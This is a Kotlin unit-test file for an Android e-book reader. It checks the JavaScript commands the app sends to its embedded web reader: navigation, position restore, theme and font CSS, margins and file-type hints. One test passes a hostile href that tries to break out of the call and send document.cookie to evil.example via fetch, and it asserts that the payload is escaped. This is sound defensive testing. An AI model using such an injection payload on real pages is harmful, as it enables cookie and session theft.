package app.moreader.feature.reader.web

import app.moreader.feature.reader.BookFormat
import app.moreader.feature.reader.FileHint
import app.moreader.feature.reader.foliateHint
import app.moreader.feature.reader.locator.BookPosition
import app.moreader.feature.reader.prefs.PageMargins
import app.moreader.feature.reader.prefs.ReaderFont
import app.moreader.feature.reader.prefs.ReaderPrefs
import app.moreader.feature.reader.prefs.ReaderTheme
import app.moreader.feature.reader.prefs.ReadingFlow
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class FoliateCommandsTest {
    @Test fun `commands are calls to the page's object with json arguments`() {
        assertEquals("window.moreader&&window.moreader.next(null);", FoliateCommands.next())
        assertEquals("window.moreader&&window.moreader.goToHref(\"12\");", FoliateCommands.goToHref("12"))
        assertEquals("window.moreader&&window.moreader.goToFraction(0.5);", FoliateCommands.goToFraction(0.5))
        assertEquals("window.moreader&&window.moreader.goToFraction(1.0);", FoliateCommands.goToFraction(7.0))
    }

    @Test fun `a hostile href cannot break out of the call`() {
        val js = FoliateCommands.goToHref("\"); fetch('https://evil.example/' + document.cookie); (\"")
        assertEquals("window.moreader&&window.moreader.goToHref(\"\\\"); fetch('https://evil.example/' + document.cookie); (\\\"\");", js)
    }

    @Test fun `open restores from the cfi first, as the web does`() {
        val start = BookPosition("12", progression = 0.5, totalProgression = 0.3, cfi = "epubcfi(/6/2)")
        val js = FoliateCommands.open("/book/x.mobi", BookFormat.Mobi.foliateHint("x.mobi"), start, ReaderPrefs(), systemDark = false)
        assertTrue(js, "\"restore\":{\"kind\":\"cfi\",\"cfi\":\"epubcfi(/6/2)\"}" in js)
        assertTrue(js, "\"fileName\":\"book.mobi\"" in js)
        val noCfi = FoliateCommands.open("/book/x.fb2", BookFormat.Fb2.foliateHint("x.fb2"), start.copy(cfi = null), ReaderPrefs(), false)
        assertTrue(noCfi, "\"restore\":{\"kind\":\"href\",\"href\":\"12\",\"progression\":0.5}" in noCfi)
        assertTrue(
            "\"restore\":null" in FoliateCommands.open("/book/x.fb2", BookFormat.Fb2.foliateHint("x.fb2"), null, ReaderPrefs(), false),
        )
    }

    @Test fun `settings carry the layout and the css of the web client`() {
        val prefs =
            ReaderPrefs(
                theme = ReaderTheme.Sepia,
                fontPercent = 130,
                lineHeight = 1.8,
                margins = PageMargins.Wide,
                flow = ReadingFlow.Scrolled,
            )
        val s = FoliateCommands.settings(prefs, systemDark = true)
        assertEquals("\"scrolled\"", s["flow"].toString())
        assertEquals("12", s["gap"].toString())
        assertEquals("560", s["maxInline"].toString())
        val css = FoliateCommands.chapterCss(prefs, systemDark = true)
        assertTrue("font-size: 130% !important" in css)
        assertTrue("background-color: #f4ecd8 !important" in css)
        assertTrue("color: #433422 !important" in css)
        assertTrue("line-height: 1.8 !important" in css)
        assertTrue("color-scheme: light" in css)
        assertFalse("font-family" in css)
    }

    @Test fun `auto theme and fonts`() {
        val dark = FoliateCommands.chapterCss(ReaderPrefs(font = ReaderFont.SansSerif), systemDark = true)
        assertTrue("color-scheme: dark" in dark && "#141011" in dark)
        assertTrue("font-family: sans-serif !important" in dark)
        // the dyslexia font is not shipped for these formats
        assertTrue("sans-serif" in FoliateCommands.chapterCss(ReaderPrefs(font = ReaderFont.Dyslexic), false))
    }

    @Test fun `a zipped fb2 is told by its name, everything else by content`() {
        assertEquals(FileHint("book.fb2.zip", "application/x-zip-compressed-fb2"), BookFormat.Fb2.foliateHint("Story.FB2.ZIP"))
        assertEquals(FileHint("book.fb2.zip", "application/x-zip-compressed-fb2"), BookFormat.Fb2.foliateHint("story.fbz"))
        assertEquals(FileHint("book.fb2", "application/x-fictionbook+xml"), BookFormat.Fb2.foliateHint("story.fb2"))
        assertEquals(FileHint("book.mobi", "application/x-mobipocket-ebook"), BookFormat.Mobi.foliateHint("novel.azw3"))
    }

    @Test fun `margins are the web client's`() {
        assertEquals(listOf(3, 7, 12), PageMargins.entries.map(FoliateCommands::marginGap))
        assertEquals(listOf(960, 720, 560), PageMargins.entries.map(FoliateCommands::marginMaxInline))
    }

    @Test fun `justified text and a font of one's own reach the chapter's css`() {
        val fonts = listOf(
            app.moreader.feature.reader
                .OwnFont("abc", "Mine \"{}", java.io.File("/x/abc.woff2")),
        )
        val css = FoliateCommands.chapterCss(ReaderPrefs(ownFont = "abc", justified = true), false, fonts)
        assertTrue("url(\"https://appassets.androidplatform.net/font/abc.woff2\")" in css)
        assertTrue("font-family: \"moreader-own-abc\", serif !important" in css)
        assertTrue("text-align: justify !important" in css && "hyphens: auto !important" in css)
        // The name the user gave it is never in the style sheet.
        assertFalse("Mine" in css)
        assertFalse("justify" in FoliateCommands.chapterCss(ReaderPrefs(), false))
    }
}
